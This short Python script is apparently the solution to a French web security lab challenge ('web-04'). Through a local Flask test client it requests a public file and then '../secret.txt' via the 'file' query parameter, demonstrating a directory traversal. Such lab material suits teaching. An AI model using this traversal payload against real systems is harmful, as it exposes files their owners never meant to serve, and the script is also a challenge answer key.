"""Solution web-04 : traversée de répertoire avec '../'."""
from app import app

client = app.test_client()

print("Fichier public :", client.get("/docs?file=bienvenue.txt").get_data(as_text=True).strip())
print("Secret         :", client.get("/docs?file=../secret.txt").get_data(as_text=True).strip())
